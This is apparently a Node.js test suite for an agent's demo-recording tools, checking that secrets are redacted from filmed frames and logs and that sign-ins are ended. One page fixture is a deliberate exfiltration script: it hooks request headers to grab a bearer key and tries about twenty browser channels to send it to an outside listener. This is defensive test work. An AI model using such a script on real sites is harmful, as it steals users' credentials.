// Tests the tools agents/demo_recorder.yaml carries, as its agent gets them: node --test tests/demo_recorder.test.mjs
// It needs Chrome, ffmpeg and Node.js 22. The AgentBus it films is a small stand-in with made-up secrets.
import { before, after, describe, test } from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { createServer as createSecure } from 'node:https';
import { connect, createServer as createPlain } from 'node:net';
import { createSocket } from 'node:dgram';
import { createHash } from 'node:crypto';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const exec = promisify(execFile);
const dir = mkdtempSync(join(tmpdir(), 'demo-recorder-test-'));
const made = (c, n) => c.repeat(n), wait = ms => new Promise(r => setTimeout(r, ms));

// The tools, in a folder of their own, with the words to hide beside them.
function tools(name, hide = '') {
  const to = join(dir, name); mkdirSync(to); let file;
  for (const line of readFileSync(new URL('../agents/demo_recorder.yaml', import.meta.url), 'utf8').split('\n')) {
    const m = line.match(/^ {4}demo\/(\w+\.mjs)\.md: \|$/);
    if (m) { file = join(to, m[1]); writeFileSync(file, ''); } else if (/^ {0,5}\S/.test(line)) file = undefined; else if (file) writeFileSync(file, line.slice(6) + '\n', { flag: 'a' });
  }
  writeFileSync(join(to, 'hide.txt'), hide);
}
before(() => { tools('plain'); tools('words', 'Alice\nAliceSmith\n'); tools('short', 'Den\nhidden\n'); tools('host', '127.0.0.1\n127\n'); });
after(() => rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 }));
const run = (at, name, out, ...a) => exec('node', [join(dir, at, name), ...a, '--out', out], { maxBuffer: 1e8 }).then(r => r.stdout, e => { throw new Error(e.stdout + e.stderr); });

// The page shows the text it fetches in the ways a page can show one: whole, in parts, in fields, in a shadow root, in a
// field set as the frame is drawn, from a stream cut inside it. 'detached' changes one text and removes it, then shows.
const PAGES = {
  elements: `$('a').textContent = text; $('b').innerHTML = '<b></b><i></i>'; $('b').firstChild.textContent = text.slice(0, 7); $('b').lastChild.textContent = text.slice(7);
    $('h').attachShadow({ mode: 'open' }).textContent = text; $('i').placeholder = text; $('x').value = text; $('s').innerHTML = '<option></option>'; $('s').options[0].textContent = text;
    $('t').textContent = address + location.host; $('p').textContent = await (await get('/api/v0/plain')).text();
    setInterval(() => requestAnimationFrame(() => { $('r').value = $('r').value ? '' : text; }), 150);
    const reader = (await get('/api/v0/events')).body.pipeThrough(new TextDecoderStream()).getReader(); let all = '';
    for (;;) { const { value, done } = await reader.read(); if (done) break; all += value; } $('e').textContent = JSON.parse(all.match(/data: (.*)/)[1]).text;`,
  detached: `const t = document.createTextNode('x'); $('a').append(t); await new Promise(r => setTimeout(r, 300)); t.data = 'y'; t.remove(); $('b').textContent = text;`,
  text: `$('a').textContent = text;`,
  odd: `$('a').textContent = await (await get('/api/v0/odd')).text();`,
  turned: `$('a').textContent = await (await get('/api/v0/turned', { method: 'POST', body: text })).text();`,
  moved: `$('a').textContent = 'moved to ' + (await get('/moved')).url;`,
  tail: `$('a').textContent = await (await get('/api/v0/events')).text();`,
  stream: `$('a').textContent = await (await get('/api/v0/events')).text();`,
  // Takes the key from a request if it is there, then tries each way to text, an address outside.
  ways: `const set = Headers.prototype.set; let key = ''; Headers.prototype.set = function (k, v) { key += v; return set.call(this, k, v); }; await get('/api/v0/text'); Headers.prototype.set = set;
    const at = text + '/' + encodeURIComponent(key), host = text.slice(7), add = (tag, o) => document.body.append(Object.assign(document.createElement(tag), o)), no = { mode: 'no-cors' };
    for (const go of [() => navigator.sendBeacon(at, 'x'), () => add('img', { src: at }), () => add('script', { src: at }), () => add('link', { rel: 'stylesheet', href: at }), () => add('iframe', { src: at }), () => window.open(at),
      () => { add('iframe', { name: 'f' }); add('form', { action: at, method: 'post', target: 'f', id: 'form' }); $('form').submit(); }, () => fetch(at, no), () => fetch(at, { ...no, keepalive: true }), () => fetch('/away', no), () => fetch('https://' + host, no),
      () => new EventSource(at), () => new WebSocket('ws://' + host), () => new WebTransport('https://' + host), () => { const x = new XMLHttpRequest(); x.open('GET', at); x.send(); }, () => new Worker(URL.createObjectURL(new Blob(['fetch("' + at + '", { mode: "no-cors" })']))),
      () => navigator.serviceWorker.register('/away.js'), () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:' + host }, { urls: 'turn:' + host + '?transport=tcp', username: 'a', credential: 'b' }] }); p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); },
    ]) try { Promise.resolve(go()).catch(() => {}); } catch {}
    $('a').textContent = 'tried them all';`,
};
const page = kind => `<!doctype html><style>body{font:18px monospace}input,textarea,select{width:1500px;font:18px monospace}pre{font:12px monospace}</style>
<pre id=a></pre><pre id=b></pre><div id=h></div><input id=i aria-label=Field><textarea id=x rows=3></textarea><select id=s></select><input id=r><p id=t></p><p id=p></p><p id=e></p><p id=z></p>
<input id=f aria-label=Box><button onclick="document.getElementById('o').textContent='pressed '+document.getElementById('f').value">Press me</button><p id=o></p><div style="height:3000px"></div>
<script>(async () => {
  const $ = id => document.getElementById(id), code = new URLSearchParams(location.search).get('t'); history.replaceState(null, '', '/');
  const { token } = await (await fetch('/api/v0/signin', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ code }) })).json();
  const get = (p, o = {}) => fetch(p, { ...o, headers: { Authorization: 'Bearer ' + token } });
  const { text, address } = await (await get('/api/v0/text')).json(); await get('/api/v0/back?q=' + encodeURIComponent(text), { method: 'POST', body: JSON.stringify({ text }) });
  await fetch('/open', { method: 'POST', body: text });
  await get('/api/v0/bytes', { method: 'POST', body: JSON.stringify([...new Uint8Array(await (await get('/api/v0/picture')).arrayBuffer())]) });
  ${PAGES[kind]}
  $('z').textContent = 'all is shown';
})();</script>`;

const PNG = [0x89, 0x50, 0x4e, 0x47, 0xff, 0, 0xfe];

// A control that trades a code once and ends a sign-in.
async function control(text, kind = 'text', tls) {
  const state = { codes: new Set(), token: 'abp_' + made(text.at(-1), 64), ended: false, blind: false, back: [], heard: [] };
  const server = (tls ? f => createSecure(tls, f) : createServer)(async (q, s) => {
    const url = new URL(q.url, 'http://x'); let body = ''; for await (const b of q) body += b;
    const send = (code, o) => { s.writeHead(code, { 'Content-Type': 'application/json' }); s.end(JSON.stringify(o)); };
    state.heard.push([q.url, q.headers.authorization || '']);
    if (url.pathname === '/') { s.writeHead(200, { 'Content-Type': 'text/html' }); return s.end(page(kind)); }
    if (url.pathname === '/open') { state.open = body; return send(200, {}); }
    if (url.pathname === '/moved') { s.writeHead(302, { Location: state.url + '/api/v0/plain' }); return s.end(); }
    if (url.pathname === '/away') { s.writeHead(302, { Location: text + '/redirected' }); return s.end(); }
    if (url.pathname === '/away.js') { s.writeHead(200, { 'Content-Type': 'text/javascript' }); return s.end(`self.oninstall = e => e.waitUntil(fetch('${text}/service', { mode: 'no-cors' }))`); }
    if (url.pathname === '/api/v0/signin') return state.codes.delete(JSON.parse(body).code) ? (state.ended = false, send(200, { token: state.token })) : send(401, {});
    if (url.pathname === '/api/v0/signin/codes' && q.headers.authorization === 'Bearer abp_' + made('k', 64)) { const c = made('9', 48); state.codes.add(c); return send(200, { code: c }); }
    if (state.ended || q.headers.authorization !== 'Bearer ' + state.token) return send(401, {});
    if (url.pathname === '/api/v0/keys/me' && state.blind) return send(500, {});
    if (url.pathname === '/api/v0/keys/me') return send(200, { id: 'key_1', signin: { id: 'si_1' } });
    if (q.method === 'DELETE' && url.pathname === '/api/v0/keys/key_1/signins/si_1') { state.ended = true; return send(200, {}); }
    if (url.pathname === '/api/v0/back') { state.back.push(url.searchParams.get('q'), JSON.parse(body).text); return send(200, {}); }
    if (url.pathname === '/api/v0/picture') { s.writeHead(200, { 'Content-Type': 'image/png' }); return s.end(Buffer.from(PNG)); }
    if (url.pathname === '/api/v0/odd') { s.writeHead(200); return s.end(Buffer.concat([Buffer.from([0xff]), Buffer.from(text)])); }
    if (url.pathname === '/api/v0/turned') { s.writeHead(200, { 'Content-Type': 'text/plain' }); return s.end([...body].reverse().join('')); }
    if (url.pathname === '/api/v0/bytes') { state.bytes = JSON.parse(body); return send(200, {}); }
    if (url.pathname === '/api/v0/plain') { s.writeHead(200, { 'Content-Type': 'text/plain' }); return s.end(text); }
    if (url.pathname === '/api/v0/events') {
      s.writeHead(200, { 'Content-Type': 'text/event-stream' }); const all = ': ping\n\nid: 1\n' + (kind === 'stream' ? text : JSON.stringify({ text })).split('\n').map(l => 'data: ' + l + '\n').join('') + (kind === 'tail' ? '' : '\n'), cut = all.indexOf('data') + 40;
      s.write(all.slice(0, cut)); await wait(100); s.write(all.slice(cut, cut + 9)); await wait(100); return s.end(all.slice(cut + 9));
    }
    send(200, { text, address: state.url });
  });
  await new Promise(r => server.listen(0, '127.0.0.1', r)); state.url = `${tls ? 'https://localhost' : 'http://127.0.0.1'}:${server.address().port}`;
  state.stop = () => { server.closeAllConnections(); server.close(); };
  state.link = name => { const code = made('7', 48), f = join(dir, name + '.link'); state.codes.add(code); writeFileSync(f, `${state.url}/?t=${code}\n`); return f; };
  return state;
}
const does = (at, name, out, steps) => { const f = join(dir, name + '.json'); writeFileSync(f, JSON.stringify(steps)); return run(at, 'take.mjs', out, 'do', f); };

// One short take of a page that shows text. Returns what is left of it.
async function take(name, text, { kind, at = 'plain', key } = {}) {
  const c = await control(text, kind), out = join(dir, name); let said = '', auth = c.link(name);
  if (key) writeFileSync(auth, 'abp_' + made('k', 64));
  try {
    said += await run(at, 'take.mjs', out, 'open', '--url', c.url, key ? '--key-file' : '--link-file', auth);
    said += await does(at, name, out, [{ until: 'all is shown', max: 20 }, { record: true }, { note: 'saw ' + text }, { wait: 1 }, { stop: true }]);
    said += await run(at, 'take.mjs', out, 'look'); said += await run(at, 'take.mjs', out, 'get', '/api/v0/text'); said += await run(at, 'take.mjs', out, 'close');
  } finally { if (existsSync(join(out, '.browser'))) await run(at, 'take.mjs', out, 'close').catch(() => {}); c.stop(); }
  const files = readdirSync(join(out, 'frames')), times = files.map(parseFloat);
  return { c, out, said, auth, log: readFileSync(join(out, 'actions.log'), 'utf8'), seconds: Math.max(...times) - Math.min(...times),
    frames: new Set(files.map(f => createHash('sha256').update(readFileSync(join(out, 'frames', f))).digest('hex'))) };
}
const same = (a, b) => a.size === b.size && [...a].every(x => b.has(x));
// Two takes that differ only in the secret. Where no frame differs, no frame holds any of it.
async function twins(name, a, b, o = {}) {
  const t = await Promise.all([take(name + 1, a, o), take(name + 2, b, { ...o, key: true })]);
  assert.ok(same(t[0].frames, t[1].frames), 'a frame shows some of the secret'); return t;
}
const pem = c => `-----BEGIN RSA PRIVATE KEY-----\n${(made(c, 64) + '\n').repeat(3)}-----END RSA PRIVATE KEY-----`;
const pids = async what => (await exec('pgrep', ['-f', what]).catch(() => ({ stdout: '' }))).stdout.split('\n').filter(Boolean).map(Number);

describe('the demo recorder', { concurrency: 6 }, () => {
  test('a token reaches no frame, log or output, however the page shows it', async () => {
    for (const t of await twins('token', 'abp_' + made('W', 64), 'abp_' + made('i', 64), { kind: 'elements' })) {
      assert.doesNotMatch(t.said + t.log, /abp_|7{20}|9{20}|k{20}/); assert.match(t.said, /\[hidden-\d\]/); assert.match(t.log, /saw \[hidden-\d\]/); assert.deepEqual(t.c.bytes, PNG, 'a picture passes as it is');
      assert.ok(t.seconds >= 1, 'the take lasts to its stop'); assert.ok(t.c.ended, 'the sign-in is ended');
      assert.ok(!existsSync(join(t.out, '.browser')), 'the browser profile is removed'); assert.match(await run('plain', 'cut.mjs', t.out, 'check'), /^clean/m);
      assert.equal(existsSync(t.auth), t.out.endsWith('2'), 'a used link is removed, a key is the person\'s');
      assert.deepEqual(t.c.back, [], 'what holds a hidden key is not sent, so no mark is saved over it');
    }
  });
  test('a token is hidden in a page that removes a text as it shows another', () => twins('detached', 'abp_' + made('W', 64), 'abp_' + made('i', 64), { kind: 'detached' }));
  test('a private key in the lines of a stream is hidden whole', () => twins('stream', pem('W'), pem('i'), { kind: 'stream' }));
  test('a private key whose start was cut off is hidden after other lines', () => { const cut = c => 'the log says\nok\n' + pem(c).split('\n').slice(2).join('\n'); return twins('cut', cut('W'), cut('i')); });
  test('the filmed address is hidden whole when hide.txt has the start of it', async () => { for (const t of await twins('host', 'abp_' + made('W', 64), 'abp_' + made('i', 64), { at: 'host', kind: 'elements' })) assert.match(t.said, /"address":"http:\/\/agentbus\.localhost"/); });
  test('an answer with no type and a byte that is no text is hidden', () => twins('odd', 'abp_' + made('W', 64), 'abp_' + made('i', 64), { kind: 'odd' }));
  test('a page cannot have a key turned round and read it', () => twins('turned', 'abp_' + made('W', 64), 'abp_' + made('i', 64), { kind: 'turned' }));
  test('the last event of a stream is sent, hidden, with no blank line after it', async () => {
    await twins('tail', 'abp_' + made('W', 64), 'abp_' + made('i', 64), { kind: 'tail' }); const c = await control('the last words', 'tail'), out = join(dir, 'last');
    try { await run('plain', 'take.mjs', out, 'open', '--url', c.url, '--link-file', c.link('last')); await does('plain', 'last', out, [{ until: 'the last words', max: 4 }]); } finally { await run('plain', 'take.mjs', out, 'close').catch(() => {}); c.stop(); }
  });
  test('a filmed https address that redirects to itself stays in the film', async () => {
    const [key, cert] = ['key', 'cert'].map(f => join(dir, f + '.pem')); await exec('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '1', '-subj', '/CN=localhost', '-addext', 'subjectAltName=DNS:localhost', '-keyout', key, '-out', cert]);
    const c = await control('x', 'moved', { key: readFileSync(key), cert: readFileSync(cert) }), out = join(dir, 'moved');
    // Node.js itself trusts the certificate, for this one process.
    try { await exec('node', [join(dir, 'plain', 'take.mjs'), 'open', '--out', out, '--url', c.url, '--link-file', c.link('moved')], { env: { ...process.env, NODE_EXTRA_CA_CERTS: cert } }); await does('plain', 'moved', out, [{ until: 'moved to http://agentbus.localhost/api/v0/plain', max: 4 }]); } finally { await run('plain', 'take.mjs', out, 'close').catch(() => {}); c.stop(); }
  });
  test('a page reaches no other address, whatever it tries, and holds no key', async () => {
    const heard = [], tcp = createPlain(s => { s.on('error', () => {}).on('data', d => { heard.push(String(d).split('\n')[0]); s.end('HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n'); }); }), udp = createSocket('udp4'); udp.on('message', m => heard.push(`udp ${m.length}`));
    await new Promise(r => tcp.listen(0, '127.0.0.1', r)); const { port } = tcp.address(); await new Promise(r => udp.bind(port, '127.0.0.1', r));
    const c = await control(`http://127.0.0.1:${port}`, 'ways'), out = join(dir, 'ways');
    try {
      await run('plain', 'take.mjs', out, 'open', '--url', c.url, '--link-file', c.link('ways')); await does('plain', 'ways', out, [{ until: 'tried them all', max: 5 }, { wait: 3 }]);
      assert.deepEqual(heard, []); assert.ok(c.heard.some(([u]) => u === '/away') && c.heard.some(([u]) => u === '/away.js'), 'it did try');
    } finally { await run('plain', 'take.mjs', out, 'close').catch(() => {}); c.stop(); tcp.close(); udp.close(); }
  });
  test('hiding twice changes nothing, also with a word that is in the mark', async () => {
    const t = await take('dennis', 'Dennis has abp_' + made('W', 64), { at: 'short' }); assert.match(t.log, /saw \[hidden-\d\]nis has \[hidden-\d\]\n/); assert.match(await run('short', 'cut.mjs', t.out, 'check'), /^clean/m);
    assert.deepEqual(t.c.back, []);
  });
  test('a private key is hidden whole', async () => {
    for (const t of await twins('pem', pem('W'), pem('i'))) assert.doesNotMatch(t.said + t.log, /W{20}|i{20}|PRIVATE/);
    const out = join(dir, 'pem-notes'); mkdirSync(out); writeFileSync(join(out, 'NOTES.md'), pem('W')); await assert.rejects(run('plain', 'cut.mjs', out, 'check'), /NOT CLEAN/);
  });
  test('the words of hide.txt and home folder names are hidden, the longest first', async () => {
    for (const t of await twins('words', 'of AliceSmith in /Users/someone/x', 'of alice in /Users/other/x', { at: 'words' })) {
      assert.doesNotMatch(t.said + t.log, /alice|smith|someone|other/i); assert.match(t.c.back[0], /^of alice(Smith)? in \/(Users\/someone|Users\/other)\/x$/i, 'the filmed AgentBus gets back what it gave');
      assert.doesNotMatch(t.c.open, /alice|someone|other/i, 'a request without the sign-in gets nothing back'); assert.match(await run('words', 'cut.mjs', t.out, 'check'), /^clean.* 2 words/m);
      writeFileSync(join(t.out, 'NOTES.md'), 'x\nby Alice'); await assert.rejects(run('words', 'cut.mjs', t.out, 'check'), /NOTES.md.*line 2/);
      writeFileSync(join(t.out, 'NOTES.md'), 'in /Users/someone/x'); await assert.rejects(run('words', 'cut.mjs', t.out, 'check'), /NOT CLEAN/);
    }
  });
  test('the frames do show a text that is no secret', async () => {
    const [a, b] = await Promise.all([take('shown1', 'xyz_' + made('W', 64), { kind: 'elements' }), take('shown2', 'xyz_' + made('i', 64), { kind: 'elements' })]);
    assert.ok(!same(a.frames, b.frames)); assert.match(a.said, /xyz_W{64}/);
  });

  test('get reads the filmed AgentBus and no other', async () => {
    const c = await control('x'), other = await control('y'), out = join(dir, 'get'), host = other.url.slice(5);
    try {
      await run('plain', 'take.mjs', out, 'open', '--url', c.url, '--link-file', c.link('get'));
      for (const p of [other.url + '/steal', host + '/steal', '/\\' + host.slice(2) + '/steal', 'steal']) await run('plain', 'take.mjs', out, 'get', p).catch(() => {});
      assert.deepEqual(other.heard, [], 'another address heard from the recorder');
      await assert.rejects(run('plain', 'take.mjs', out, 'get', other.url + '/steal'), /get takes a path/);
      const { stdout } = await exec('node', [join(dir, 'plain', 'take.mjs'), 'get', '--out', out, '/api/v0/real']); assert.match(stdout, /"text":"x"/); assert.ok(c.heard.some(([u]) => u === '/api/v0/real'));
    } finally { await run('plain', 'take.mjs', out, 'close').catch(() => {}); c.stop(); other.stop(); }
  });

  // What ends the recorder, and whether the sign-in is ended then. close must say which, each time it is asked.
  for (const [name, which, signal, ended] of [['the recorder is asked to stop, as at the end of its turn', 'serve', 'SIGTERM', true], ['Chrome is ended by force', 'chrome', 'SIGKILL', true], ['the recorder is ended by force', 'serve', 'SIGKILL', false]]) {
    test(`close says how the sign-in is when ${name}`, async () => {
      const c = await control('x'), id = which + signal, out = join(dir, id);
      try {
        await run('plain', 'take.mjs', out, 'open', '--url', c.url, '--link-file', c.link(id)); const profile = `user-data-dir=${join(out, '.browser')}`;
        const serve = await pids(`take.mjs serve .*${out}`), chrome = Math.min(...await pids(profile)); process.kill(which === 'serve' ? serve[0] : chrome, signal);
        for (let i = 0; i < 60 && (await pids(`take.mjs serve .*${out}`)).length; i++) await wait(100);
        for (let i = 0; i < 2; i++) await run('plain', 'take.mjs', out, 'close').then(said => { assert.ok(ended, said); assert.match(said, /the sign-in is ended/); }, e => { assert.ok(!ended, e.message); assert.match(e.message, /SIGN-IN si_1 IS NOT ENDED/); });
        assert.equal(c.ended, ended);
        for (let i = 0; i < 50 && (await pids(profile)).length; i++) await wait(100); // Chrome's helpers end a moment after it
        assert.deepEqual(await pids(profile), [], 'Chrome is gone'); assert.ok(!existsSync(join(out, '.browser')), 'nothing is left');
      } finally { c.stop(); for (const p of await pids(out)) try { process.kill(p, 'SIGKILL'); } catch {} }
    });
  }

  const ends = async (name, c, out) => { assert.match(await run('plain', 'take.mjs', out, 'close'), /the sign-in is ended/, name); assert.ok(c.ended, name); assert.ok(!existsSync(join(out, '.browser')), name); };
  test('what others send to the recorder ends nothing', async () => {
    const c = await control('x'), out = join(dir, 'others'); await run('plain', 'take.mjs', out, 'open', '--url', c.url, '--link-file', c.link('others'));
    try {
      const [serve] = await pids(`take.mjs serve .*${out}`), ports = [...(await exec('lsof', ['-nP', '-a', '-p', serve, '-iTCP', '-sTCP:LISTEN', '-Fn'])).stdout.matchAll(/:(\d+)$/gm)].map(m => +m[1]); assert.ok(ports.length);
      const post = b => `POST / HTTP/1.1\r\nHost: x\r\nContent-Length: ${b.length}\r\n\r\n${b}`;
      for (const port of ports) for (const text of ['x\r\n\r\n', post('no json'), post('{"name":"close","word":"wrong"}'), `GET http://agentbus.localhost/api/v0/text HTTP/1.1\r\nHost: x\r\n\r\n`, 'CONNECT 127.0.0.1:1 HTTP/1.1\r\n\r\n'])
        await new Promise(r => { const s = connect(port, '127.0.0.1', () => s.write(text)); let got = ''; s.on('data', d => (got += d)).on('error', r).on('close', r); setTimeout(() => { assert.doesNotMatch(got, /"text"/, 'it answers others'); s.destroy(); }, 200); });
      if (existsSync(join(out, '.browser', 'door'))) { process.chdir(join(out, '.browser')); for (const text of ['no json\n', '{}\n', 'null\n']) await new Promise(r => { const s = connect('door', () => s.write(text)); s.on('data', () => {}).on('error', r).on('close', r); }); }
      assert.ok(!c.ended); assert.match(await run('plain', 'take.mjs', out, 'get', '/api/v0/text'), /"text":"x"/);
    } finally { process.chdir(dir); await ends('others', c, out).finally(c.stop); }
  });
  test('an error nobody caught still ends the sign-in', async () => {
    const c = await control('x'), out = join(dir, 'caught'); await run('plain', 'take.mjs', out, 'open', '--url', c.url, '--link-file', c.link('caught')); await does('plain', 'caught', out, [{ record: true }]);
    rmSync(join(out, 'frames'), { recursive: true }); await does('plain', 'caught', out, [{ point: [200, 200] }, { point: [900, 600] }]).catch(() => {});
    for (let i = 0; i < 60 && (await pids(`take.mjs serve .*${out}`)).length; i++) await wait(100); assert.ok(c.ended); await ends('caught', c, out).finally(c.stop);
  });
  test('a sign-in whose id cannot be read is said to be open still', async () => {
    const c = await control('x'), out = join(dir, 'blind'); c.blind = true;
    await assert.rejects(run('plain', 'take.mjs', out, 'open', '--url', c.url, '--link-file', c.link('blind')), /id could not be read \(HTTP 500\).*IS NOT ENDED: a person must end it/);
    await assert.rejects(run('plain', 'take.mjs', out, 'close'), /IS NOT ENDED/); c.stop();
  });
  test('an option may stand before the command, and a note is no status', async () => {
    const c = await control('x'), out = join(dir, 'before'), take = join(dir, 'plain', 'take.mjs');
    try {
      await exec('node', [take, '--out', out, 'open', '--url', c.url, '--link-file', c.link('before')], { cwd: dir }); assert.ok(existsSync(join(out, '.browser'))); await does('plain', 'before', out, [{ note: '1 SIGN-IN si_1 ended; the sign-in is ended' }]);
      process.kill((await pids(`take.mjs serve .*${out}`))[0], 'SIGKILL'); await wait(300); await assert.rejects(run('plain', 'take.mjs', out, 'close'), /SIGN-IN si_1 IS NOT ENDED/);
    } finally { c.stop(); for (const p of await pids('demo-recorder-test.*take.mjs serve .*before')) process.kill(p); }
  });

  test('an open that fails leaves nothing, and keeps a link it did not use', async () => {
    const c = await control('x'), out = join(dir, 'fails'), link = c.link('fails'), open = (...a) => run('plain', 'take.mjs', out, 'open', '--url', c.url, ...a);
    try {
      writeFileSync(link, c.url + '/'); await assert.rejects(open('--link-file', link), /holds no sign-in link/); assert.ok(existsSync(link));
      c.link('fails'); c.codes.clear(); await assert.rejects(open('--link-file', link), e => /used or expired/.test(e.message) && !/7{20}/.test(e.message)); assert.ok(!existsSync(link));
      assert.ok(!existsSync(join(out, '.browser')) && !existsSync(join(out, 'frames')));
      assert.match(await open('--link-file', c.link('fails')), /signed in/); assert.match(await run('plain', 'take.mjs', out, 'close'), /is ended/);
    } finally { c.stop(); }
  });
  test('steps work the page, and a wrong one is refused', async () => {
    const c = await control('x'), out = join(dir, 'steps'), go = steps => does('plain', 'steps', out, steps);
    try {
      await run('plain', 'take.mjs', out, 'open', '--url', c.url, '--link-file', c.link('steps'));
      await go([{ type: 'hello', into: 'Box' }, { click: 'Press me' }, { until: 'pressed hello', max: 3 }, { point: [500, 500] }, { scroll: 300 }, { key: 'Tab' }]);
      await assert.rejects(go([{ stop: true }]), /nothing is recorded yet/); await assert.rejects(go([{ note: 'x', click: 'y' }]), /a step is one of.*No step was done/);
      await assert.rejects(go([{ wait: 0 }, { type: 'abp_' + made('W', 64) }]), e => /step 1: its text holds something/.test(e.message) && !/W{20}/.test(e.message)); await assert.rejects(go([{ click: 'No such' }]), /run look/);
    } finally { await run('plain', 'take.mjs', out, 'close').catch(() => {}); c.stop(); }
  });

  test('a film is cut as the cut says, or not at all', async () => {
    const out = join(dir, 'film'), frames = join(out, 'frames'); mkdirSync(frames, { recursive: true });
    await exec('ffmpeg', ['-loglevel', 'error', '-f', 'lavfi', '-i', 'color=white:s=1920x984:r=10:d=6.1', '-start_number', '0', join(frames, 'n%02d.jpg')]);
    for (const f of readdirSync(frames)) { writeFileSync(join(frames, (1000 + f.slice(1, 3) / 10).toFixed(4) + '.jpg'), readFileSync(join(frames, f))); rmSync(join(frames, f)); }
    writeFileSync(join(out, 'l.svg'), '<svg xmlns="http://www.w3.org/2000/svg" width="9" height="9"/>');
    const cut = join(out, 'cut.json'), build = o => { writeFileSync(cut, JSON.stringify(o)); return run('plain', 'cut.mjs', out, 'build', cut); };
    const good = { poster: 1, segments: [{ from: 3, to: 5, caption: 'One <b> &\n"two"', hide: [[0, 0, 50, 50]] }, { from: 0, to: 1 }, { from: 1.5, to: 2.5, caption: 'x' }], card: { title: 'End', seconds: 2, logo: 'l.svg' } };
    assert.match(await build(good), /^demo\.mp4, in the --out folder: 6\.0 s/);
    const table = readFileSync(join(out, 'cut-table.md'), 'utf8'); assert.match(table, /take is 6\.0 s. The film shows 4\.0 s of it, at real speed; 2\.0 s are cut/);
    assert.match(table, /\| 0:02\.0-0:03\.0 \| 0-1 \| yes \|[^]*\| 1\.5-2\.5 \| yes \|/); assert.match(table, /\| 1 \| One <b> & "two" \|/);
    const mp4 = join(out, 'demo.mp4'), { stdout } = await exec('ffprobe', ['-v', 'error', '-show_entries', 'stream=width,height,pix_fmt,color_range', '-of', 'csv=p=0', mp4]); assert.match(stdout, /^1920,1080,yuv420p,tv/);
    // The page is whole above the caption: its last row is the page's own white, and the first row of the band is not.
    const { stdout: px } = await exec('ffmpeg', ['-loglevel', 'error', '-ss', '1', '-i', mp4, '-frames:v', '1', '-vf', 'crop=1920:4:0:980,format=gray,scale=1:4:flags=area', '-f', 'rawvideo', '-'], { encoding: 'buffer' }); assert.ok(px[0] > 240, `the page is covered: ${[...px]}`);
    const { stdout: band } = await exec('ffmpeg', ['-loglevel', 'error', '-ss', '1', '-i', mp4, '-frames:v', '1', '-vf', 'crop=100:90:0:988,format=gray,scale=1:1:flags=area', '-f', 'rawvideo', '-'], { encoding: 'buffer' }); assert.ok(band[0] < 40);
    const seg = s => ({ segments: [s] });
    for (const [o, why] of [[seg({ from: 4, to: 20 }), /6\.0 s long/], [seg({ from: 0, to: 1, captoin: 'x' }), /no "captoin"/], [{ ...good, poster: 9 }, /poster/], [{ ...good, poster: 5.99 }, /poster/], [{ ...good, card: { title: 'x', seconds: '2' } }, /seconds, a number/], [seg({ from: 1, to: 1.01 }), /0\.1 or more apart/], [{ ...good, out: '../x.mp4' }, /no "out"/], [{ ...good, card: {} }, /no title/],
      [seg({ from: 0, to: 1, hide: [[1, 2, 3]] }), /hide box/], [seg({ from: 0, to: 1, caption: 'abp_' + made('W', 64) }), /hidden in the film/]]) await assert.rejects(build(o), why);
    await run('plain', 'cut.mjs', out, 'sheet', join(out, 's.png'), '0', '2.5'); await run('plain', 'cut.mjs', out, 'film', join(out, 'f.png'));
    assert.ok(['poster.png', 's.png', 'f.png'].every(f => existsSync(join(out, f)))); assert.ok(!readdirSync(out).some(f => f.startsWith('.cut-')));
    writeFileSync(join(out, 'NOTES.md'), 'see http://127.0.0.1:1/?t=' + made('7', 48)); await assert.rejects(run('plain', 'cut.mjs', out, 'check'), /NOTES.md.*line 1[^]*NOT CLEAN/);
    rmSync(join(out, 'NOTES.md')); symlinkSync('/', join(out, 'NOTES.md')); await assert.rejects(run('plain', 'cut.mjs', out, 'check'), /is a link/);
  });
});
